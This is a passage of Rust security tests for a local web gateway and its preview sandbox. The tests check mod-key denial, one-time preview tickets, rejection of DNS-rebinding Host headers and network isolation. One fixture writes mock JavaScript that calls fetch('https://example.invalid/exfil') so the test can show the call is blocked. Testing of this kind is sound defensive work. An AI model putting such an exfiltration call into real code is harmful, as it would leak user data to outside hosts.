            terminals: Arc::new(Mutex::new(TerminalManager::new())),
            agents: Arc::new(Mutex::new(AgentManager::new())),
            connection: Arc::new(Mutex::new(ConnectionSnapshot {
                mode: BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(HostRegistry::new()),
            paths,
            dev_defaults: false,
            config_dir: config_dir.clone(),
            data_dir,
            state_dir,
            cache_dir: cache_dir.clone(),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };
        let mods = WebModRegistry::new(
            ctx.user_mods_dir.clone(),
            ctx.user_frame_dir.clone(),
            cache_dir,
        );
        let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(4);
        let gateway = build_web_gateway(&ctx, None);
        let state = WebState {
            ctx,
            gateway,
            mods,
            web_dir: None,
            bound_addr: None,
            required_token: None,
            runtime_ready_tx,
            dev: None,
        };

        // 1. 普通 Mod 和无 mod_key 调用均被拒绝
        let (reply_mod, outcome_mod) = dispatch_ws_call(
            &state,
            &call_frame("v1.devtools.panel.get", Some("conversation"), Some("conversation")),
        )
        .await;
        assert_eq!(outcome_mod, HostCallOutcome::Denied);
        assert_eq!(reply_mod["ok"], false);

        let (reply_anon, outcome_anon) =
            dispatch_ws_call(&state, &call_frame("v1.devtools.panel.get", None, None)).await;
        assert_eq!(outcome_anon, HostCallOutcome::Denied);
        assert_eq!(reply_anon["ok"], false);

        // 2. 内置 frame/devtools 可读取只读总览（且不包含 token 等敏感字段）
        let (reply_frame, outcome_frame) = dispatch_ws_call(
            &state,
            &call_frame(
                "v1.devtools.panel.get",
                Some("frame/devtools"),
                Some("frame:devtools"),
            ),
        )
        .await;
        assert_eq!(outcome_frame, HostCallOutcome::Ok);
        assert_eq!(reply_frame["ok"], true);
        assert_eq!(reply_frame["data"]["enabled"], false);
        assert_eq!(reply_frame["data"]["layout"]["active"], "main");
        assert!(reply_frame["data"]["runtime"].is_object());
        assert!(reply_frame["data"]["console"]["diagnostics"].is_array());
        assert!(reply_frame["data"]["previews"].is_array());
        assert!(reply_frame["data"]["tests"].is_array());
        assert!(
            !state
                .ctx
                .registry
                .method_names()
                .iter()
                .any(|m| m.contains("devtools"))
        );

        let _ = fs::remove_dir_all(&root);
    }

    fn cdp_test_serial_lock() -> &'static tokio::sync::Mutex<()> {
        static LOCK: std::sync::OnceLock<tokio::sync::Mutex<()>> = std::sync::OnceLock::new();
        LOCK.get_or_init(|| tokio::sync::Mutex::new(()))
    }

    #[tokio::test]
    async fn standalone_preview_route_enforces_ticket_runtime_ready_and_cdp_fetch_isolation() {
        let _cdp_guard = cdp_test_serial_lock().lock().await;
        use ewe_core::{
            agent::AgentManager,
            bot::BotStore,
            bridge::{BridgeMode, ConnectionSnapshot},
            copy_store::CopyCommandRouter,
            host::HostRegistry,
            project::ProjectStore,
            snapshot::LiveSnapshotStore,
            terminal::TerminalManager,
        };
        use ewe_shell::{engine::ShellEngine, paths::EwePaths};
        use tokio::io::{AsyncReadExt, AsyncWriteExt};

        let root =
            std::env::temp_dir().join(format!("ewe-standalone-preview-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let web_dir = root.join("web");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();
        fs::create_dir_all(&web_dir).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();

        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        let paths = EwePaths {
            config_dir: config_dir.clone(),
            data_dir: data_dir.clone(),
            state_dir: state_dir.clone(),
            cache_dir: cache_dir.clone(),
        };
        let snapshots = Arc::new(Mutex::new(LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let (state_tx, _) = tokio::sync::broadcast::channel(8);
        let ctx = PlatformContext {
            shell,
            snapshots,
            command_router: Arc::new(Mutex::new(CopyCommandRouter::new())),
            projects: Arc::new(Mutex::new(ProjectStore::new())),
            bots: Arc::new(Mutex::new(BotStore::new())),
            trust: Arc::new(Mutex::new(ewe_core::trust::ProjectTrustStore::new())),
            terminals: Arc::new(Mutex::new(TerminalManager::new())),
            agents: Arc::new(Mutex::new(AgentManager::new())),
            connection: Arc::new(Mutex::new(ConnectionSnapshot {
                mode: BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(HostRegistry::new()),
            paths,
            dev_defaults: false,
            config_dir: config_dir.clone(),
            data_dir,
            state_dir,
            cache_dir: cache_dir.clone(),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let shared =
            ewe_devtools::start_shared(ctx.dev_context(), "web", Some(web_dir.clone())).unwrap();
        let mods = WebModRegistry::with_observations(
            ctx.user_mods_dir.clone(),
            ctx.user_frame_dir.clone(),
            cache_dir.clone(),
            Some(shared.obs.clone()),
        );
        shared.attach_web(
            mods.clone(),
            Arc::new(WebRuntimeProbe),
            Some(web_dir.clone()),
            addr,
        );
        let dev = Some(DevWebState {
            addr,
            obs: shared.obs.clone(),
            previews: shared.previews.clone(),
            shared: shared.clone(),
            shell_nonce: generate_shell_nonce(),
        });

        let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(4);
        let gateway = build_web_gateway(&ctx, dev.as_ref());
        let state = WebState {
            ctx,
            gateway,
            mods,
            web_dir: Some(web_dir.clone()),
            bound_addr: Some(addr),
            // 故意配置强生产令牌，验证独立预览路由不依赖生产 Token，同时 /api/state 仍受保护
            required_token: Some("prod-secret-token".into()),
            runtime_ready_tx,
            dev,
        };
        let app = Router::new()
            .route("/api/state", get(api_state))
            .route("/nsh/nsh.wasm", get(serve_nsh_wasm))
            .route("/nsh/nsh.js", get(serve_nsh_js))
            .route("/nsh/browser/{file}", get(serve_nsh_browser_js))
            .route("/__dev/preview.html", get(serve_dev_preview_html))
            .route("/__dev/preview.bundle.js", get(serve_dev_preview_bundle))
            .route("/__dev/preview.state", post(serve_dev_preview_state))
            .route("/__dev/preview.cmd", get(serve_dev_preview_cmd))
            .with_state(state);
        let server_task = tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });

        async fn http_get(addr: SocketAddr, host: &str, path: &str) -> (u16, String) {
            let mut stream = tokio::net::TcpStream::connect(addr).await.unwrap();
            let req = format!("GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n");
            stream.write_all(req.as_bytes()).await.unwrap();
            let mut buf = String::new();
            stream.read_to_string(&mut buf).await.unwrap();
            let status = buf
                .lines()
                .next()
                .and_then(|l| l.split_whitespace().nth(1))
                .and_then(|s| s.parse::<u16>().ok())
                .unwrap_or(0);
            (status, buf)
        }

        let payload = PreviewHub::build_standalone_payload(
            "p-a2".into(),
            "session-stats".into(),
            "rev-a2".into(),
            1,
            json!({"host": ["v1.agent.active.get"]}),
            "export const sentinel = 'bundle-ok';".into(),
            "two-sessions",
            "theme-dark",
        )
        .unwrap();
        let mut handle = shared.previews.issue_standalone_ticket(payload).unwrap();
        let ticket = handle.ticket;

        // 1. 错误 Host 被拒绝（防 DNS rebinding），且不消费 ticket
        let (bad_host_status, _) = http_get(
            addr,
            "evil.example:8080",
            &format!("/__dev/preview.html?ticket={ticket}"),
        )
        .await;
        assert_eq!(bad_host_status, 403);

        // 2. 缺失运行时文件时返回 503 runtime_not_ready（且不消费 ticket）
        let (not_ready_status, not_ready_body) = http_get(
            addr,
            &addr.to_string(),
            &format!("/__dev/preview.html?ticket={ticket}"),
        )
        .await;
        assert_eq!(not_ready_status, 503);
        assert!(not_ready_body.contains("runtime_not_ready"));

        // 3. 写入最小模拟 NSH 运行时目录后，无需生产 Token 即可一次性读取 HTML 与 bundle
        let nsh_dir = web_dir.join("nsh");
        fs::create_dir_all(nsh_dir.join("browser")).unwrap();
        fs::write(nsh_dir.join("nsh.wasm"), b"\0asm").unwrap();
        fs::write(
            nsh_dir.join("nsh.js"),
            "export async function createPlayer(root){ root.textContent = 'PREVIEW_MOUNTED'; return { hostEvent(){}, async runModule(){ fetch('/api/state').catch(()=>{}); fetch('https://example.invalid/exfil').catch(()=>{}); } }; }",
        )
        .unwrap();
        for f in runtime_builder::OFFICIAL_BROWSER_JS_FILES {
            fs::write(nsh_dir.join("browser").join(f), "").unwrap();
        }

        let (ok_html_status, ok_html_raw) = http_get(
            addr,
            &addr.to_string(),
            &format!("/__dev/preview.html?ticket={ticket}"),
        )
        .await;
        assert_eq!(ok_html_status, 200);
        assert!(ok_html_raw.contains("cache-control: no-store"));
        assert!(ok_html_raw.contains("content-security-policy:"));
        assert!(ok_html_raw.contains("p-a2"));
        assert!(!ok_html_raw.contains("prod-secret-token"));

        // 重复使用同一 ticket 读取 HTML 被拒绝
        let (reuse_html_status, _) = http_get(
            addr,
            &addr.to_string(),
            &format!("/__dev/preview.html?ticket={ticket}"),
        )
        .await;
        assert_eq!(reuse_html_status, 401);

        // bundle 也可一次性读取，二次读取被拒绝
        let (ok_js_status, ok_js_raw) = http_get(
            addr,
            &addr.to_string(),
            &format!("/__dev/preview.bundle.js?ticket={ticket}"),
        )
        .await;
        assert_eq!(ok_js_status, 200);
        assert!(ok_js_raw.contains("bundle-ok"));

        let (reuse_js_status, _) = http_get(
            addr,
            &addr.to_string(),
            &format!("/__dev/preview.bundle.js?ticket={ticket}"),
        )
        .await;
        assert_eq!(reuse_js_status, 401);

        // /__dev/preview.state 一次性投递挂载终态，重复投递被拒绝
        let mut post_stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let body = r#"{"state":"mounted"}"#;
        let post_req = format!(
            "POST /__dev/preview.state?ticket={ticket} HTTP/1.1\r\nHost: {addr}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        post_stream.write_all(post_req.as_bytes()).await.unwrap();
        let mut post_resp = String::new();
        post_stream.read_to_string(&mut post_resp).await.unwrap();
        assert!(post_resp.starts_with("HTTP/1.1 204"));
        assert_eq!(handle.receipt_rx.try_recv().unwrap().state, "mounted");

        let mut post_again = tokio::net::TcpStream::connect(addr).await.unwrap();
        post_again.write_all(post_req.as_bytes()).await.unwrap();
        let mut post_again_resp = String::new();
        post_again
            .read_to_string(&mut post_again_resp)
            .await
            .unwrap();
        assert!(post_again_resp.starts_with("HTTP/1.1 401"));

        // 4. 若本机有可用无头浏览器，通过 CDP 实际打开独立预览页，验证 Fetch.enable 拦截 /api/state 与外网
        if let Some(binary) = ewe_devtools::headless::cdp::detect_browser() {
            let payload_cdp = PreviewHub::build_standalone_payload(
                "p-a2-cdp".into(),
                "session-stats".into(),
                "rev-a2-cdp".into(),
                1,
                json!({}),
                "export default {};".into(),
                "two-sessions",
                "theme-dark",
            )
            .unwrap();
            let ticket_cdp = shared
                .previews
                .issue_standalone_ticket(payload_cdp)
                .unwrap()
                .ticket;
            let mgr = Arc::new(ewe_devtools::headless::cdp::CdpManager::new(
                Some(binary),
                ewe_devtools::headless::cdp::CdpTimeouts::default(),
            ));
            let page = mgr
                .open_isolated_page(
                    PreviewHub::standalone_fetch_policy(addr.port()),
                    ewe_devtools::headless::cdp::Viewport {
                        width: 360,
                        height: 240,
                        device_scale_factor: 1.0,
                    },
                )
                .await
                .unwrap();
            page.navigate(&format!(
                "http://127.0.0.1:{}/__dev/preview.html?ticket={ticket_cdp}",
                addr.port()
            ))
            .await
            .unwrap();
            let mut diags = Vec::new();
            for _ in 0..80 {
                diags = page.diagnostics();
                let has_api = diags
                    .iter()
                    .any(|d| d.source == "fetch" && d.message.contains("/api/state"));
                let has_ext = diags.iter().any(|d| {
                    d.message.contains("example.invalid")
                        && (d.source == "fetch"
                            || (d.source == "log" && d.message.contains("Content Security Policy")))
                });
                if has_api && has_ext {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            assert!(
                diags
                    .iter()
                    .any(|d| d.source == "fetch" && d.message.contains("/api/state")),
                "expected /api/state to be blocked by CDP Fetch policy, got {diags:?}"
            );
            assert!(
                diags.iter().any(|d| {
                    d.message.contains("example.invalid")
                        && (d.source == "fetch"
                            || (d.source == "log" && d.message.contains("Content Security Policy")))
                }),
                "expected external fetch to be blocked by CSP or CDP Fetch policy, got {diags:?}"
            );
            page.close().await.unwrap();
            mgr.shutdown().await;
        }

        server_task.abort();
        let _ = fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn ws_dispatch_denies_unkeyed_privileged_calls_and_empty_mod_key() {
        use ewe_core::{
            agent::AgentManager,
            bot::BotStore,
            bridge::{BridgeMode, ConnectionSnapshot},
            copy_store::CopyCommandRouter,
            host::HostRegistry,
            project::ProjectStore,
            snapshot::LiveSnapshotStore,
            terminal::TerminalManager,
        };
        use ewe_shell::{engine::ShellEngine, paths::EwePaths};

        let root = std::env::temp_dir().join(format!("ewe-web-sec-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();

        let paths = EwePaths {
            config_dir: config_dir.clone(),
            data_dir: data_dir.clone(),
            state_dir: state_dir.clone(),
            cache_dir: cache_dir.clone(),
        };
        let snapshots = Arc::new(Mutex::new(LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let (state_tx, _) = tokio::sync::broadcast::channel(4);
        let ctx = PlatformContext {
            shell,
            snapshots,
            command_router: Arc::new(Mutex::new(CopyCommandRouter::new())),
            projects: Arc::new(Mutex::new(ProjectStore::new())),
            bots: Arc::new(Mutex::new(BotStore::new())),
            trust: Arc::new(Mutex::new(ewe_core::trust::ProjectTrustStore::new())),
            terminals: Arc::new(Mutex::new(TerminalManager::new())),
            agents: Arc::new(Mutex::new(AgentManager::new())),
            connection: Arc::new(Mutex::new(ConnectionSnapshot {
                mode: BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(HostRegistry::new()),
            paths,
            dev_defaults: false,
            config_dir,
            data_dir,
            state_dir,
            cache_dir: cache_dir.clone(),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };
        let mods = WebModRegistry::new(
            ctx.user_mods_dir.clone(),
            ctx.user_frame_dir.clone(),
            cache_dir,
        );
        let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(4);
        let gateway = build_web_gateway(&ctx, None);
        let state = WebState {
            ctx,
            gateway,
            mods,
            web_dir: None,
            bound_addr: Some(SocketAddr::from(([127, 0, 0, 1], 8080))),
            required_token: None,
            runtime_ready_tx,
            dev: None,
        };

        // 无 modKey 不能调用终端/Agent 等特权方法
        let (_, outcome) =
            dispatch_ws_call(&state, &call_frame(host_methods::TERMINAL_RUN, None, None)).await;
        assert_eq!(outcome, HostCallOutcome::Denied);

        // 空字符串 modKey 一律拒绝（即使调用 v1.command.run）
        let (_, empty_outcome) = dispatch_ws_call(
            &state,
            &call_frame(host_methods::COMMAND_RUN, Some(""), None),
        )
        .await;
        assert_eq!(empty_outcome, HostCallOutcome::Denied);

        // Host 校验拒绝非 loopback Host（防 DNS rebinding）
        let mut bad_headers = HeaderMap::new();
        bad_headers.insert(
            header::HOST,
            HeaderValue::from_static("localhost.evil.com:8080"),
        );
        assert!(!is_request_host_allowed(&state, &bad_headers));

        let mut ok_headers = HeaderMap::new();
        ok_headers.insert(header::HOST, HeaderValue::from_static("localhost:8080"));
        assert!(is_request_host_allowed(&state, &ok_headers));

        let _ = fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn ws_dispatch_allows_web_shell_chrome_methods_and_denies_other_privileged_calls() {
        use ewe_core::{
            agent::{AgentManager, AgentModule},
            bot::BotStore,
            bridge::{BridgeMode, ConnectionSnapshot},
            copy_store::CopyCommandRouter,
            host::HostRegistry,
            project::ProjectStore,
            snapshot::LiveSnapshotStore,
            terminal::TerminalManager,
        };
        use ewe_shell::{engine::ShellEngine, module::ShellModule, paths::EwePaths};

        let root = std::env::temp_dir().join(format!("ewe-web-shell-rpc-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();

        let paths = EwePaths {
            config_dir: config_dir.clone(),
            data_dir: data_dir.clone(),
            state_dir: state_dir.clone(),
            cache_dir: cache_dir.clone(),
        };
        let snapshots = Arc::new(Mutex::new(LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let projects = Arc::new(Mutex::new(ProjectStore::new()));
        let bots = Arc::new(Mutex::new(BotStore::new()));
        let agents = Arc::new(Mutex::new(AgentManager::new()));

        let mut registry = HostRegistry::new();
        let shell_module = ShellModule::new(Arc::clone(&shell), Arc::new(|| {}));
        registry.register_module(&shell_module);
        let agent_module = AgentModule::new(
            Arc::clone(&agents),
            Arc::clone(&projects),
            Arc::clone(&bots),
            Arc::clone(&snapshots),
            None,
            Arc::new(|| {}),
        );
        registry.register_module(&agent_module);

        let (state_tx, _) = tokio::sync::broadcast::channel(4);
        let ctx = PlatformContext {
            shell: Arc::clone(&shell),
            snapshots,
            command_router: Arc::new(Mutex::new(CopyCommandRouter::new())),
            projects,
            bots,
            trust: Arc::new(Mutex::new(ewe_core::trust::ProjectTrustStore::new())),
            terminals: Arc::new(Mutex::new(TerminalManager::new())),
            agents: Arc::clone(&agents),
            connection: Arc::new(Mutex::new(ConnectionSnapshot {
                mode: BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(registry),
            paths,
            dev_defaults: false,
            config_dir,
            data_dir,
            state_dir,
            cache_dir: cache_dir.clone(),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };
        let mods = WebModRegistry::new(
            ctx.user_mods_dir.clone(),
            ctx.user_frame_dir.clone(),
            cache_dir,
        );
        let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(4);
        let gateway = build_web_gateway(&ctx, None);
        let state = WebState {
            ctx,
            gateway,
            mods,
            web_dir: None,
            bound_addr: Some(SocketAddr::from(([127, 0, 0, 1], 8080))),
            required_token: None,
            runtime_ready_tx,
            dev: None,
        };

        let shell_call = |method: &str, data: Value| WsCallFrame {
            call_id: format!("shell-{method}"),
            method: method.into(),
            data,
            mod_key: None,
            copy_id: None,
        };

        // 1. Workspace 模式切换、Details 开关、PanelTabBar 操作、历史前进/后退
        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(host_methods::WORKSPACE_MODE_SET, json!({ "mode": "studio" })),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);
        assert_eq!(resp["data"]["mode"], "studio");

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(host_methods::WORKSPACE_MODE_GET, json!({})),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["data"]["mode"], "studio");

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(host_methods::WORKSPACE_DETAILS_TOGGLE, json!({})),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);
        let details_after_toggle = resp["data"]["open"].as_bool().unwrap();

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::WORKSPACE_DETAILS_SET,
                json!({ "open": !details_after_toggle }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["data"]["open"], !details_after_toggle);

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::WORKSPACE_PANELS_LIST,
                json!({ "slot": "workspace-side" }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::WORKSPACE_PANEL_OPEN,
                json!({ "slot": "workspace-side" }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::WORKSPACE_PANEL_EXPAND,
                json!({ "slot": "workspace-side", "expanded": true }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::WORKSPACE_PANEL_CLOSE,
                json!({ "slot": "workspace-side" }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(host_methods::WORKSPACE_HISTORY_GO, json!({ "delta": -1 })),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);

        // 2. 顶栏与 Mod+N 的会话操作：新建、重命名/归档、删除
        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(host_methods::AGENT_ACTIVE_SET, json!({ "scope": "studio" })),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);
        let new_cid = resp["data"]["activeConversationId"]
            .as_str()
            .expect("new activeConversationId")
            .to_string();
        assert!(!new_cid.is_empty());

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::AGENT_UPDATE,
                json!({ "conversationId": new_cid, "title": "Renamed Session", "concluded": true }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);
        assert_eq!(resp["data"]["conversation"]["title"], "Renamed Session");
        assert_eq!(resp["data"]["conversation"]["concluded"], true);

        let (resp, outcome) = dispatch_ws_call(
            &state,
            &shell_call(
                host_methods::AGENT_DELETE,
                json!({ "conversationId": new_cid }),
            ),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(resp["ok"], true);
        assert!(agents.lock().unwrap().get(&new_cid).is_none());

        // 3. 白名单外的特权方法仍被无 modKey 拒绝
        for denied_method in [
            host_methods::TERMINAL_RUN,
            host_methods::AGENT_SEND,
            host_methods::AGENT_ACTIVE_GET,
            host_methods::SETTINGS_SET,
            "v1.devtools.panel.get",
        ] {
            let (resp, outcome) =
                dispatch_ws_call(&state, &shell_call(denied_method, json!({}))).await;
            assert_eq!(
                outcome,
                HostCallOutcome::Denied,
                "unkeyed call to {denied_method} must remain denied"
            );
            assert_eq!(resp["ok"], false);
        }

        // 4. 空字符串 / 空白 modKey 对白名单方法也一律拒绝
        for method in [
            host_methods::WORKSPACE_MODE_SET,
            host_methods::AGENT_DELETE,
        ] {
            let (_, empty_outcome) =
                dispatch_ws_call(&state, &call_frame(method, Some("   "), None)).await;
            assert_eq!(empty_outcome, HostCallOutcome::Denied);
        }

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn embedded_index_html_shell_rpc_methods_are_all_whitelisted() {
        let mut discovered = std::collections::BTreeSet::new();
        for prefix in ["callHost(\"", "callShell(\""] {
            let mut rest = EMBEDDED_INDEX_HTML;
            while let Some(idx) = rest.find(prefix) {
                rest = &rest[idx + prefix.len()..];
                if let Some(end) = rest.find('"') {
                    let method = &rest[..end];
                    if method.starts_with("v1.") {
                        discovered.insert(method.to_string());
                    }
                    rest = &rest[end + 1..];
                }
            }
        }
        assert!(
            !discovered.is_empty(),
            "expected embedded index.html to invoke v1.* shell RPCs"
        );
        for method in &discovered {
            assert!(
                WEB_SHELL_ALLOWED_METHODS.contains(&method.as_str()),
                "index.html calls `{method}` without modKey, but it is missing from WEB_SHELL_ALLOWED_METHODS"
            );
        }
    }

    #[tokio::test]
    async fn details_mod_reads_unredacted_active_conversation_over_gateway_and_ws() {
        use ewe_core::{
            agent::{AgentManager, AgentModule, SubagentCarrier, SubagentRun, SubagentUsage},
            bot::BotStore,
            bridge::{AgentTurnState, BridgeMode, ConnectionSnapshot},
            copy_store::CopyCommandRouter,
            host::{HostRegistry, authorize_snapshot_topic, host_events},
            project::ProjectStore,
            snapshot::{LiveSnapshotStore, topics},
            terminal::TerminalManager,
        };
        use ewe_shell::{engine::ShellEngine, paths::EwePaths};

        let root = std::env::temp_dir().join(format!("ewe-details-cap-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();

        let paths = EwePaths {
            config_dir: config_dir.clone(),
            data_dir: data_dir.clone(),
            state_dir: state_dir.clone(),
            cache_dir: cache_dir.clone(),
        };
        let snapshots = Arc::new(Mutex::new(LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let projects = Arc::new(Mutex::new(ProjectStore::new()));
        let bots = Arc::new(Mutex::new(BotStore::new()));
        let agents = Arc::new(Mutex::new(AgentManager::new()));
        let active_id = {
            let mut guard = agents.lock().unwrap();
            let id = guard.active_conversation_id().to_string();
            let conv = guard.get_or_create(&id);
            conv.machine_id = Some("worker-prod-1".into());
            conv.cwd = Some("/workspace/demo".into());
            conv.branch = Some("feat/details".into());
            conv.context_tokens = 42_000;
            conv.context_window = Some(128_000);
            conv.diff_added = 12;
            conv.diff_removed = 3;
            conv.subagent_runs.push(SubagentRun {
                id: "run-details-1".into(),
                parent_turn_id: "turn-1".into(),
                parent_tool_call_id: None,
                title: "Code Reviewer".into(),
                role_label: Some("reviewer".into()),
                cwd: Some("/workspace/demo".into()),
                carrier: SubagentCarrier::Embedded {
                    native_session_id: None,
                    can_cancel: false,
                    background: false,
                },
                state: AgentTurnState::Running,
                model_provenance: None,
                started_at: 1,
                finished_at: None,
                error_message: None,
                summary: None,
                usage: SubagentUsage::default(),
                pending_permissions: Vec::new(),
                promoted_thread_id: None,
                transcript: Vec::new(),
            });
            id
        };

        let mut registry = HostRegistry::new();
        let agent_module = AgentModule::new(
            Arc::clone(&agents),
            Arc::clone(&projects),
            Arc::clone(&bots),
            Arc::clone(&snapshots),
            None,
            Arc::new(|| {}),
        );
        registry.register_module(&agent_module);

        let (state_tx, _) = tokio::sync::broadcast::channel(4);
        let ctx = PlatformContext {
            shell,
            snapshots,
            command_router: Arc::new(Mutex::new(CopyCommandRouter::new())),
            projects,
            bots,
            trust: Arc::new(Mutex::new(ewe_core::trust::ProjectTrustStore::new())),
            terminals: Arc::new(Mutex::new(TerminalManager::new())),
            agents: Arc::clone(&agents),
            connection: Arc::new(Mutex::new(ConnectionSnapshot {
                mode: BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(registry),
            paths,
            dev_defaults: false,
            config_dir,
            data_dir,
            state_dir,
            cache_dir: cache_dir.clone(),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };
        let mods = WebModRegistry::new(
            ctx.user_mods_dir.clone(),
            ctx.user_frame_dir.clone(),
            cache_dir,
